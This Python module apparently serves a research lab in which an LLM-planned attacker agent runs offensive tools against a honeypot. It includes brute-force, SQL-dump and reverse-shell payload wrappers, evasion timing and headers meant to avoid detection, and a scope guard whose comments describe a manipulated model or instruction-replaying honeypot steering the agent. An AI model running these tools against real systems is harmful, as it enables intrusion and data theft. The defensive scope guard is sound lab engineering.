"""
Executor: Async wrapper for offensive security tools.

29 tools across 7 attack categories:
  Recon      : whois, dig, subfinder, theHarvester, whatweb, arp_scan, masscan
  Scan       : nmap, nc_probe, tcpdump
  Enum       : nikto, gobuster, ffuf, wfuzz, enum4linux, smbclient, cewl
  Web        : curl, wget_spider, commix, xsser
  Auth       : hydra, medusa
  Exploit    : sqlmap, sqlmap_dump, searchsploit, msfconsole, msfvenom
  Post/Exfil : linpeas, wget_recursive

All timeouts are conservative to avoid hanging the agent loop.
Tools are expected to be available inside the attacker Docker container.
"""

import asyncio
import hashlib
import ipaddress
import os
import random
import re
import signal
import shutil
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, ClassVar

from loguru import logger
from pydantic import BaseModel, Field


class ToolResult(BaseModel):
    stdout: str = ""
    stderr: str = ""
    return_code: int = 0
    duration_ms: int = 0
    timestamp: str = Field(default_factory=lambda: datetime.now(timezone.utc).isoformat())
    skip_reason: str = ""          # e.g. "dry_run", "unknown_tool"
    http_status: int | None = None
    http_location: str = ""
    response_fingerprint: str = ""


class Executor:

    # Registry of tools expected to be on $PATH (used by preflight)
    _TOOLS_ON_PATH: ClassVar[list[str]] = [
        "whois", "dig", "subfinder", "theHarvester", "whatweb", "arp-scan",
        "masscan", "nmap", "nc", "tcpdump", "nikto", "gobuster", "ffuf",
        "wfuzz", "enum4linux", "smbclient", "cewl", "curl", "wget",
        "commix", "xsser", "hydra", "medusa", "sqlmap", "searchsploit",
        "msfconsole", "msfvenom", "bash",  # bash for linpeas
    ]

    # Per-tool injection format for X-AISec-Session header. When self.session_id
    # is set (Agent.run propagates the session filename here), every HTTP-emitting
    # tool ships a deterministic correlation key the honeypot then captures.
    # nmap injects via NSE http.headers (only emitted by http-* scripts; harmless
    # when no such script runs). xsser exposes a generic --header flag. nuclei
    # supports the standard -H flag. Tools without a reliable header hook (hydra
    # brute-force, cewl ruby client, pure-L3 tools like dig/masscan/arp_scan) are
    # silently skipped; their traffic stays correlatable via time_window only.
    _RD_INJECT: ClassVar[dict[str, list[str]]] = {
        "curl":     ["-H", "X-AISec-Session: {sid}"],
        "gobuster": ["-H", "X-AISec-Session: {sid}"],
        "ffuf":     ["-H", "X-AISec-Session: {sid}"],
        "wfuzz":    ["-H", "X-AISec-Session: {sid}"],
        "sqlmap":   ["--header=X-AISec-Session: {sid}"],
        "nikto":    ["-Header", "X-AISec-Session: {sid}"],
        "wget":     ["--header=X-AISec-Session: {sid}"],
        "whatweb":  ["--header=X-AISec-Session: {sid}"],
        "commix":   ["--headers=X-AISec-Session: {sid}"],
        "nmap":     ["--script-args", "http.headers.X-AISec-Session={sid}"],
        "xsser":    ["--header", "X-AISec-Session: {sid}"],
        "nuclei":   ["-H", "X-AISec-Session: {sid}"],
    }

    _HTTP_HEADER_FLAGS: ClassVar[dict[str, list[str]]] = {
        "curl": ["-H", "{header}"],
        "gobuster": ["-H", "{header}"],
        "ffuf": ["-H", "{header}"],
        "wfuzz": ["-H", "{header}"],
        "sqlmap": ["--headers={header}"],
        "nikto": ["-Header", "{header}"],
        "wget": ["--header={header}"],
        "whatweb": ["--header", "{header}"],
        "commix": ["--headers={header}"],
    }

    # wfuzz parses the target URL as a positional argument and treats any token
    # that follows it as a second positional, aborting with "Fatal exception:
    # Too many arguments." Session-header injection and adversarial mutations
    # both append flags at the tail, so the URL has to be shifted back to last
    # right before exec. Listed here so other URL-last tools can join.
    _URL_LAST_TOOLS: ClassVar[tuple[str, ...]] = ("wfuzz",)

    _COOKIE_FILE = "/tmp/aisec_adversarial_cookies.txt"
    _HTTP_STATUS_RE = re.compile(r"^HTTP/\d(?:\.\d)?\s+(\d{3})\b", re.MULTILINE)
    _HTTP_LOCATION_RE = re.compile(r"(?im)^location:\s*(.+?)\s*$")

    # Lab scope guard (enforced in _run once Agent.run sets target_ip). The plan
    # is LLM JSON (attacker/planner.py) and the analyzer is fed raw honeypot
    # output, so a manipulated model, or a honeypot that replays instructions,
    # could otherwise aim a tool at the cloud metadata IP / a LAN CIDR, or hand
    # the agent host arbitrary code through a tool flag. create_subprocess_exec
    # already blocks shell metacharacters; this blocks off-target hosts and
    # local-execution flags.
    _IPV4_RE: ClassVar[re.Pattern] = re.compile(r"\b\d{1,3}(?:\.\d{1,3}){3}\b")
    # IPv6 literals, bracketed or bare. Deliberately loose: a false match (a
    # timestamp, a MAC) fails ipaddress parsing in _ip_in_scope and is allowed,
    # so the only risk a looser pattern carries is a missed real address, not a
    # wrong block. Three or more colon groups, so "12:34" alone does not match.
    _IPV6_RE: ClassVar[re.Pattern] = re.compile(
        r"\[?[0-9A-Fa-f]{0,4}(?::[0-9A-Fa-f]{0,4}){2,}\]?"
    )
    _LAB_SUBNETS: ClassVar[tuple[str, ...]] = ("172.18.0.0/16", "172.20.0.0/16")
    # Flags that execute attacker-supplied code on the AGENT host (not the lab
    # target). sqlmap --eval runs Python locally; --os-cmd/--os-shell run on the
    # target DB server, which is the lab honeypot, so those stay allowed.
    _LOCAL_EXEC_FLAGS: ClassVar[tuple[str, ...]] = ("--eval",)
    _LINPEAS_ALLOWED: ClassVar[tuple[str, ...]] = (
        "/usr/local/bin/linpeas.sh",
        "/opt/linpeas.sh",
    )

    def __init__(self) -> None:
        self._preflight_done = False
        self._available_tools: set[str] = set()
        # Set by Agent.run() once a session timestamp is known. Honeypot reads
        # the resulting `X-AISec-Session` header into rd_session_id so the
        # rd_correlator can link back at confidence=high.
        self.session_id: str | None = None
        # Set by Agent.run(). While None the scope guard is inert, so unit tests
        # that construct a bare Executor() keep their existing behavior.
        self.target_ip: str | None = None
        self.adversarial_profile: dict[str, Any] = {}
        self._last_action_ts: float | None = None

    def _ip_in_scope(self, ip_str: str) -> bool:
        try:
            ip = ipaddress.ip_address(ip_str)
        except ValueError:
            # Not an IP literal (a hostname): lab DNS resolves in-network.
            return True
        if self.target_ip and ip_str == self.target_ip:
            return True
        if ip.is_loopback:
            return True
        return any(ip in ipaddress.ip_network(net) for net in self._LAB_SUBNETS)

    @staticmethod
    def _local_exec_arg(cmd: list[str]) -> str | None:
        """Detect flags that run attacker-chosen code on the AGENT host in forms
        the flat _LOCAL_EXEC_FLAGS substring match cannot express. An LLM plan
        step's args reach argv verbatim (agent.py dispatch), and the read-only
        code mounts only close the WRITE half of a write-then-execute chain (the
        data volume stays writable), so the EXECUTE half is closed here:

          nmap --script=<path>  loads arbitrary Lua from the filesystem into the
            NSE engine (which is not sandboxed). Bundled categories/names such as
            --script=vuln or --script=http-enum carry no path separator and stay
            allowed; only a filesystem-path value is refused.
          tcpdump -z <cmd>      runs a command on every capture rotation.
        """
        tool = str(cmd[0]).lower() if cmd else ""
        if tool == "tcpdump":
            for part in cmd[1:]:
                low = str(part).lower()
                if low == "-z" or low.startswith("-z="):
                    return "tcpdump_postrotate"
        if tool == "nmap":
            for i, part in enumerate(cmd):
                low = str(part).lower()
                val: str | None = None
                if low.startswith("--script="):
                    val = str(part).split("=", 1)[1]
                elif low == "--script" and i + 1 < len(cmd):
                    val = str(cmd[i + 1])
                if val and ("/" in val or val.startswith((".", "~")) or val.endswith(".lua")):
                    return "nse_script_path"
        return None

    def _scope_violation(self, cmd: list[str]) -> str | None:
        """Return why `cmd` is out of lab scope, or None. Inert until target_ip is set."""
        if not self.target_ip:
            return None
        rendered = " ".join(str(part) for part in cmd)
        low = rendered.lower()
        for flag in self._LOCAL_EXEC_FLAGS:
            if flag in low:
                return f"local_exec_flag:{flag}"
        arg_exec = self._local_exec_arg(cmd)
        if arg_exec:
            return f"local_exec_flag:{arg_exec}"
        for match in self._IPV4_RE.findall(rendered):
            if not self._ip_in_scope(match):
                return f"out_of_scope_host:{match}"
        for match in self._IPV6_RE.findall(rendered):
            literal = match.strip("[]")
            if not literal or ":" not in literal:
                continue
            if not self._ip_in_scope(literal):
                return f"out_of_scope_host:{literal}"
        return None

    def set_adversarial_profile(self, profile: dict[str, Any] | None) -> None:
        """Enable command-level evasion behavior for adversarial experiments."""
        self.adversarial_profile = profile or {}

    def _strategy_params(self, strategy: str) -> dict[str, Any]:
        raw = self.adversarial_profile.get(strategy)
        return raw if isinstance(raw, dict) else {}

    def _inject_rd_session_header(self, cmd: list[str]) -> list[str]:
        """Append the X-AISec-Session injection flags for HTTP-emitting tools.

        Returns a new list to keep call sites pure. No-op when session_id
        isn't set, when cmd is empty, or when the tool isn't HTTP-based.
        """
        if not self.session_id or not cmd:
            return cmd
        tool = cmd[0]
        spec = self._RD_INJECT.get(tool)
        if not spec:
            return cmd
        addition = [s.format(sid=self.session_id) for s in spec]
        # Append at the END so we never break tools that require a positional
        # subcommand (e.g. `gobuster dir`) right after argv[0].
        return list(cmd) + addition

    def _append_http_header(self, cmd: list[str], header: str) -> list[str]:
        if not cmd:
            return cmd
        spec = self._HTTP_HEADER_FLAGS.get(cmd[0])
        if not spec:
            return cmd
        return list(cmd) + [part.format(header=header) for part in spec]

    def _normalize_url_last(self, cmd: list[str]) -> list[str]:
        """Move the fuzzing URL back to the final position for URL-last tools.

        run_wfuzz emits the URL last, but _inject_rd_session_header and the
        adversarial mutator both append flags after it; wfuzz then reads those
        flags as extra positionals and dies with 'Too many arguments'. The URL
        is the token carrying the FUZZ keyword (run_wfuzz guarantees one).
        """
        if not cmd or cmd[0] not in self._URL_LAST_TOOLS:
            return cmd
        url_idx = next((i for i, part in enumerate(cmd) if "FUZZ" in str(part)), None)
        if url_idx is None or url_idx == len(cmd) - 1:
            return cmd
        out = list(cmd)
        out.append(out.pop(url_idx))
        return out

    def _subprocess_env(self) -> dict[str, str]:
        """Environment for tool subprocesses with a guaranteed-writable HOME.

        The attacker container runs as a non-root user with HOME unset, so it
        resolves to '/' and tools that create a dotdir on first run fail:
        msfconsole -> 'mkdir //.msf4: Permission denied', searchsploit ->
        ~/.searchsploit_rc. Point HOME at a writable dir when the inherited one
        is missing or read-only; leave a good HOME (local dev) untouched.
        """
        env = os.environ.copy()
        home = env.get("HOME", "")
        if not home or not os.access(home, os.W_OK):
            env["HOME"] = tempfile.gettempdir()
        return env

    def _apply_adversarial_command_mutations(self, cmd: list[str]) -> list[str]:
        """Mutate HTTP-emitting commands according to active evasion strategies."""
        if not self.adversarial_profile or not cmd:
            return cmd
        out = list(cmd)

        if "browser_like" in self.adversarial_profile:
            headers = {
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/124.0.0.0 Safari/537.36"
                ),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
            }
            for key, value in headers.items():
                out = self._append_http_header(out, f"{key}: {value}")

        if "session_respect" in self.adversarial_profile:
            tool = out[0]
            if tool == "curl":
                out += ["-c", self._COOKIE_FILE, "-b", self._COOKIE_FILE]
            elif tool == "wget":
                out += [
                    "--save-cookies", self._COOKIE_FILE,
                    "--load-cookies", self._COOKIE_FILE,
                    "--keep-session-cookies",
                ]

        if "payload_mimicry" in self.adversarial_profile:
            noise = "".join(random.choice("abcdef0123456789") for _ in range(12))
            out = self._append_http_header(out, f"X-AISec-Noise: {noise}")

        return out

    def _adversarial_skip_reason(self, cmd: list[str]) -> str | None:
        if "no_mcp_probe" not in self.adversarial_profile:
            return None
        forbidden = self._strategy_params("no_mcp_probe").get("forbidden_paths", [])
        if not forbidden:
            return None
        rendered = " ".join(str(part).lower() for part in cmd)
        for path in forbidden:
            if str(path).lower() in rendered:
                return f"adversarial_no_mcp_probe:{path}"
        return None

    async def _apply_adversarial_delay(self) -> None:
        if not self.adversarial_profile:
            return

        delay_s = 0.0
        jitter = self._strategy_params("jitter_timing").get("jitter_ms")
        if isinstance(jitter, (list, tuple)) and len(jitter) == 2:
            delay_s += random.uniform(float(jitter[0]), float(jitter[1])) / 1000.0

        long_pauses = self._strategy_params("long_pauses")
        pause_prob = float(long_pauses.get("pause_prob", 0.0) or 0.0)
        pause_duration = long_pauses.get("pause_duration_s")
        if (
            pause_prob > 0
            and isinstance(pause_duration, (list, tuple))
            and len(pause_duration) == 2
            and random.random() < pause_prob
        ):
            delay_s += random.uniform(float(pause_duration[0]), float(pause_duration[1]))

        low_volume = self._strategy_params("low_volume")
        max_apm = float(low_volume.get("max_apm", 0.0) or 0.0)
        if max_apm > 0:
            min_gap = 60.0 / max_apm
            now = time.perf_counter()
            if self._last_action_ts is not None:
                elapsed = now - self._last_action_ts
                if elapsed < min_gap:
                    delay_s += min_gap - elapsed

        if delay_s > 0:
            logger.debug(f"[Executor] adversarial delay {delay_s:.2f}s")
            await asyncio.sleep(delay_s)
        self._last_action_ts = time.perf_counter()

    @classmethod
    def _extract_http_metadata(cls, stdout: str) -> tuple[int | None, str, str]:
        status: int | None = None
        location = ""
        fingerprint = ""
        if stdout:
            m = cls._HTTP_STATUS_RE.search(stdout)
            if m:
                try:
                    status = int(m.group(1))
                except ValueError:
                    status = None
            loc = cls._HTTP_LOCATION_RE.search(stdout)
            if loc:
                location = loc.group(1).strip()[:512]
            if status is not None:
                normalized = "\n".join(line.strip() for line in stdout.splitlines()[:80]).strip()
                fingerprint = hashlib.sha1(normalized.encode("utf-8", errors="replace")).hexdigest()[:16]
        return status, location, fingerprint

    async def _terminate_process_tree(self, proc: asyncio.subprocess.Process | None) -> None:
        if proc is None:
            return
        try:
            if proc.pid is not None and os.name != "nt":
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except Exception:
                    proc.kill()
            else:
                proc.kill()
        except ProcessLookupError:
            return
        except Exception as exc:
            logger.debug(f"[Executor] process-tree kill fallback failed: {exc}")
            try:
                proc.kill()
            except Exception:
                pass
        try:
            await asyncio.wait_for(proc.wait(), timeout=5)
        except Exception:
            pass

    async def preflight_check(self) -> dict[str, bool]:
        """Verify which offensive tools are available on $PATH.
        Logs warnings for missing tools so the operator knows the environment
        is incomplete. Returns a dict {tool_name: available_bool}.
        """
        if self._preflight_done:
            return {t: t in self._available_tools for t in self._TOOLS_ON_PATH}

        logger.info("[Executor] Running preflight tool check...")
        available: dict[str, bool] = {}
        missing: list[str] = []

        for tool in self._TOOLS_ON_PATH:
            # Use asyncio.to_thread to avoid blocking the event loop
            found = await asyncio.to_thread(shutil.which, tool)
            ok = found is not None
            available[tool] = ok
            if ok:
                self._available_tools.add(tool)
            else:
                missing.append(tool)

        self._preflight_done = True
        logger.success(f"[Executor] Preflight complete — {len(self._available_tools)}/{len(self._TOOLS_ON_PATH)} tools available")
        if missing:
            logger.warning(f"[Executor] Missing tools: {', '.join(missing)}")
        return available

    # Recon

    async def run_whois(self, target: str) -> ToolResult:
        return await self._run(["whois", target], timeout=30)

    async def run_dig(self, domain: str, record_type: str = "ANY") -> ToolResult:
        return await self._run(["dig", "+noall", "+answer", record_type, domain], timeout=30)

    async def run_subfinder(self, domain: str, args: list[str] | None = None) -> ToolResult:
        cmd = ["subfinder", "-d", domain, "-silent"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=120)

    async def run_theHarvester(
        self, domain: str, sources: str = "google,bing,dnsdumpster", args: list[str] | None = None
    ) -> ToolResult:
        cmd = ["theHarvester", "-d", domain, "-b", sources]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=180)

    async def run_whatweb(self, url: str, args: list[str] | None = None) -> ToolResult:
        cmd = ["whatweb", "--log-brief=-", url]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=60)

    async def run_arp_scan(self, network: str) -> ToolResult:
        # --localnet does not accept a network argument; pass the network directly
        # or fall back to --localnet when no network is given.
        net = network.strip() if network else ""
        if net:
            return await self._run(["arp-scan", net], timeout=60)
        return await self._run(["arp-scan", "--localnet"], timeout=60)

    async def run_masscan(
        self, target: str, ports: str = "1-65535", rate: int = 1000
    ) -> ToolResult:
        # --wait 0 prevents masscan from hanging after scan completion.
        # Shorter timeout (60s) because masscan should be fast; if it hangs,
        # we fail fast and let the agent fall back to nmap.
        cmd = ["masscan", target, f"-p{ports}", f"--rate={rate}", "--open", "--wait", "0"]
        return await self._run(cmd, timeout=60)

    # Scan

    async def run_nmap(self, target: str, args: list[str] | None = None) -> ToolResult:
        cmd = ["nmap", "-oX", "-"] + (args or []) + [target]
        return await self._run(cmd, timeout=300)

    async def run_nc_probe(self, host: str, port: int) -> ToolResult:
        """Quick TCP banner grab via netcat."""
        cmd = ["nc", "-zv", "-w", "5", host, str(port)]
        return await self._run(cmd, timeout=15)

    async def run_tcpdump(
        self, interface: str = "eth0", filter_str: str = "", duration_s: int = 30
    ) -> ToolResult:
        cmd = ["timeout", str(duration_s), "tcpdump", "-i", interface, "-c", "500", "-nn"]
        if filter_str:
            cmd += filter_str.split()
        return await self._run(cmd, timeout=duration_s + 10)

    # Enumeration

    async def run_nikto(self, target: str, args: list[str] | None = None) -> ToolResult:
        cmd = ["nikto", "-h", target, "-Format", "txt"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=300)

    async def run_gobuster(
        self, url: str, wordlist: str | None = None, args: list[str] | None = None
    ) -> ToolResult:
        wl = wordlist or "/usr/share/wordlists/dirb/common.txt"
        cmd = ["gobuster", "dir", "-u", url, "-w", wl, "-q", "--no-progress"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=300)

    async def run_ffuf(
        self, url: str, wordlist: str | None = None, args: list[str] | None = None
    ) -> ToolResult:
        wl = wordlist or "/usr/share/wordlists/dirb/common.txt"
        fuzz_url = url if "FUZZ" in url else url.rstrip("/") + "/FUZZ"
        cmd = ["ffuf", "-u", fuzz_url, "-w", wl, "-s"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=300)

    async def run_wfuzz(
        self, url: str, wordlist: str | None = None, args: list[str] | None = None
    ) -> ToolResult:
        wl = wordlist or "/usr/share/wordlists/dirb/common.txt"
        fuzz_url = url if "FUZZ" in url else url + "/FUZZ"
        # wfuzz requires the URL to be the final positional argument; keep any
        # caller-supplied args as options before it (_normalize_url_last also
        # guards this once _run appends the session/adversarial header flags).
        cmd = ["wfuzz", "-w", wl, "--hc", "404"]
        if args:
            cmd.extend(args)
        cmd.append(fuzz_url)
        return await self._run(cmd, timeout=300)

    async def run_enum4linux(self, target: str, args: list[str] | None = None) -> ToolResult:
        cmd = ["enum4linux", "-a", target]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=180)

    async def run_smbclient(
        self, target: str, share: str = "", args: list[str] | None = None
    ) -> ToolResult:
        if share:
            cmd = ["smbclient", f"//{target}/{share}", "-N", "-c", "ls"]
        else:
            cmd = ["smbclient", "-L", f"//{target}", "-N"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=60)

    async def run_cewl(
        self, url: str, depth: int = 2, output_file: str = "/tmp/cewl_wordlist.txt",
        args: list[str] | None = None
    ) -> ToolResult:
        cmd = ["cewl", "-d", str(depth), "-m", "5", "-w", output_file, url]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=120)

    # Web attacks

    async def run_curl(
        self,
        url: str,
        method: str = "GET",
        headers: dict[str, str] | None = None,
        body: str | None = None,
        args: list[str] | None = None,
    ) -> ToolResult:
        cmd = ["curl", "-s", "-i", "-X", method, "--max-time", "30"]
        for k, v in (headers or {}).items():
            cmd += ["-H", f"{k}: {v}"]
        if body is not None:
            cmd += ["-d", body]
        if args:
            cmd.extend(args)
        cmd.append(url)
        return await self._run(cmd, timeout=60)

    async def run_wget_spider(self, url: str, depth: int = 2) -> ToolResult:
        """Crawl a site and list discovered URLs."""
        cmd = [
            "wget", "--spider", "--recursive", f"--level={depth}",
            "--no-verbose", "--no-check-certificate",
            "--reject=jpg,jpeg,gif,png,css,js,ico,woff,ttf",
            url,
        ]
        return await self._run(cmd, timeout=120)

    async def run_commix(self, url: str, args: list[str] | None = None) -> ToolResult:
        """Command injection testing."""
        cmd = ["commix", "--url", url, "--batch", "--level", "2"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=300)

    async def run_xsser(self, url: str, args: list[str] | None = None) -> ToolResult:
        """XSS testing."""
        cmd = ["xsser", "--url", url, "--auto"]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=180)

    # Authentication attacks

    async def run_hydra(
        self,
        target: str,
        service: str,
        userlist: str,
        passlist: str,
        args: list[str] | None = None,
    ) -> ToolResult:
        """Brute-force authentication.

        service examples: ssh, ftp, http-post-form, mysql, smb
        For http-post-form: service should be the full form spec.
        """
        cmd = [
            "hydra", "-L", userlist, "-P", passlist,
            "-t", "4", "-f", "-q",
            target, service,
        ]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=600)

    async def run_medusa(
        self,
        target: str,
        service: str,
        userlist: str,
        passlist: str,
        args: list[str] | None = None,
    ) -> ToolResult:
        cmd = [
            "medusa", "-h", target, "-U", userlist, "-P", passlist,
            "-M", service, "-t", "4", "-f",
        ]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=600)

    # SQLi / DB exfiltration

    async def run_sqlmap(self, url: str, params: list[str] | None = None) -> ToolResult:
        cmd = ["sqlmap", "-u", url, "--batch", "--flush-session"]
        if params:
            cmd.extend(params)
        return await self._run(cmd, timeout=300)

    async def run_sqlmap_dump(
        self,
        url: str,
        db: str = "",
        table: str = "",
        args: list[str] | None = None,
    ) -> ToolResult:
        """Full database dump. Use after SQLi is confirmed."""
        cmd = ["sqlmap", "-u", url, "--batch", "--dump"]
        if db:
            cmd += ["--dbms-cred", db, "-D", db]
        if table:
            cmd += ["-T", table]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=600)

    # Exploit research

    async def run_searchsploit(self, query: str, args: list[str] | None = None) -> ToolResult:
        cmd = ["searchsploit", "--json", query]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=30)

    async def run_msfconsole(self, resource_commands: list[str]) -> ToolResult:
        """Run Metasploit via a temporary resource file.

        resource_commands: list of msfconsole commands, e.g.:
          ['use exploit/multi/handler', 'set PAYLOAD linux/x86/shell_reverse_tcp',
           'set LHOST 0.0.0.0', 'set LPORT 4444', 'run -j', 'sleep 30', 'exit']
        """
        # A resource file can drop into interactive Ruby (`<ruby>…</ruby>`, `irb`),
        # which is arbitrary code execution on the agent host driven by LLM text.
        joined_low = "\n".join(str(c) for c in resource_commands).lower()
        for token in ("<ruby", "irb"):
            if token in joined_low:
                logger.warning(
                    f"[Executor] Refused msfconsole resource with local-exec token {token!r}"
                )
                return ToolResult(
                    stdout=f"blocked: msf_local_exec:{token}",
                    stderr="refused by lab scope guard",
                    return_code=126,
                    duration_ms=0,
                    skip_reason="msf_local_exec",
                )
        with tempfile.NamedTemporaryFile(
            mode="w", suffix=".rc", delete=False, prefix="/tmp/msf_"
        ) as f:
            f.write("\n".join(resource_commands) + "\n")
            rc_path = f.name
        try:
            cmd = ["msfconsole", "-q", "-r", rc_path]
            return await self._run(cmd, timeout=600)
        finally:
            Path(rc_path).unlink(missing_ok=True)

    async def run_msfvenom(
        self,
        payload: str,
        lhost: str,
        lport: int,
        output_format: str = "elf",
        output_path: str = "/tmp/payload",
        args: list[str] | None = None,
    ) -> ToolResult:
        """Generate a payload with msfvenom.

        payload examples:
          linux/x86/shell_reverse_tcp
          linux/x64/meterpreter_reverse_tcp
          php/meterpreter_reverse_tcp
          windows/x64/meterpreter/reverse_tcp
        """
        cmd = [
            "msfvenom",
            "-p", payload,
            f"LHOST={lhost}", f"LPORT={lport}",
            "-f", output_format,
            "-o", output_path,
        ]
        if args:
            cmd.extend(args)
        return await self._run(cmd, timeout=120)

    # Post-exploitation

    async def run_linpeas(self, script_path: str = "/usr/local/bin/linpeas.sh") -> ToolResult:
        """Run linpeas privilege escalation enumeration script."""
        # script_path is LLM-controlled; `bash <path>` on an arbitrary file is a
        # write-then-execute primitive when chained with a tool that dropped a
        # file (wget_recursive, msfvenom). Pin it to the real linpeas binary.
        if script_path not in self._LINPEAS_ALLOWED:
            logger.warning(f"[Executor] Refused linpeas with non-allowlisted path {script_path!r}")
            return ToolResult(
                stdout=f"blocked: linpeas_path:{script_path}",
                stderr="refused by lab scope guard",
                return_code=126,
                duration_ms=0,
                skip_reason="linpeas_path",
            )
        return await self._run(["bash", script_path, "-a"], timeout=300)

    async def run_wget_recursive(
        self, url: str, depth: int = 3, output_dir: str = "/tmp/wget_exfil"
    ) -> ToolResult:
        """Recursively download site content for offline analysis/exfiltration."""
        cmd = [
            "wget", "--recursive", f"--level={depth}",
            "--no-parent", "--no-check-certificate",
            f"--directory-prefix={output_dir}", url,
        ]
        return await self._run(cmd, timeout=300)

    # Internal runner

    async def _run(self, cmd: list[str], timeout: float = 300.0) -> ToolResult:
        skip_reason = self._adversarial_skip_reason(cmd)
        if skip_reason:
            logger.info(f"[Executor] Skipping command due to {skip_reason}")
            return ToolResult(
                stdout=f"skipped: {skip_reason}",
                stderr="",
                return_code=0,
                duration_ms=0,
                skip_reason=skip_reason,
            )
        scope_reason = self._scope_violation(cmd)
        if scope_reason:
            logger.warning(
                f"[Executor] Refused out-of-scope command ({scope_reason}): "
                f"{' '.join(str(c) for c in cmd)}"
            )
            return ToolResult(
                stdout=f"blocked: {scope_reason}",
                stderr="refused by lab scope guard",
                return_code=126,
                duration_ms=0,
                skip_reason=scope_reason,
            )
        cmd = self._inject_rd_session_header(cmd)
        cmd = self._apply_adversarial_command_mutations(cmd)
        cmd = self._normalize_url_last(cmd)
        cmd_str = " ".join(str(c) for c in cmd)
        tool_name = cmd[0] if cmd else "unknown"
        logger.debug(f"[Executor] Starting: {cmd_str}")
        start = time.perf_counter()

        proc: asyncio.subprocess.Process | None = None
        try:
            await self._apply_adversarial_delay()
            subprocess_kwargs: dict[str, Any] = {"env": self._subprocess_env()}
            if os.name != "nt":
                subprocess_kwargs["start_new_session"] = True
            proc = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
                **subprocess_kwargs,
            )
            stdout_bytes, stderr_bytes = await asyncio.wait_for(
                proc.communicate(), timeout=timeout
            )
            return_code = proc.returncode if proc.returncode is not None else -3
        except asyncio.TimeoutError:
            logger.warning(f"[Executor] Timeout after {timeout}s: {cmd_str}")
            await self._terminate_process_tree(proc)
            stdout_bytes = b""
            stderr_bytes = f"Command timed out after {timeout}s".encode()
            return_code = -1
        except Exception as exc:
            logger.error(f"[Executor] Exception running {cmd_str}: {exc}")
            await self._terminate_process_tree(proc)
            stdout_bytes = b""
            stderr_bytes = str(exc).encode()
            return_code = -2

        duration_ms = int((time.perf_counter() - start) * 1000)
        stdout_text = stdout_bytes.decode(errors="replace")
        stderr_text = stderr_bytes.decode(errors="replace")
        http_status, http_location, response_fingerprint = self._extract_http_metadata(stdout_text)
        result = ToolResult(
            stdout=stdout_text,
            stderr=stderr_text,
            return_code=return_code,
            duration_ms=duration_ms,
            http_status=http_status,
            http_location=http_location,
            response_fingerprint=response_fingerprint,
        )
        # Structured log line: easy to grep / parse without hurting perf
        if return_code == 0:
            logger.debug(
                f"[Executor] tool={tool_name} duration_ms={duration_ms} rc={return_code} "
                f"stdout_len={len(result.stdout)} stderr_len={len(result.stderr)}"
            )
        else:
            logger.info(
                f"[Executor] tool={tool_name} duration_ms={duration_ms} rc={return_code} "
                f"stderr_preview={result.stderr[:200]!r}"
            )
        return result
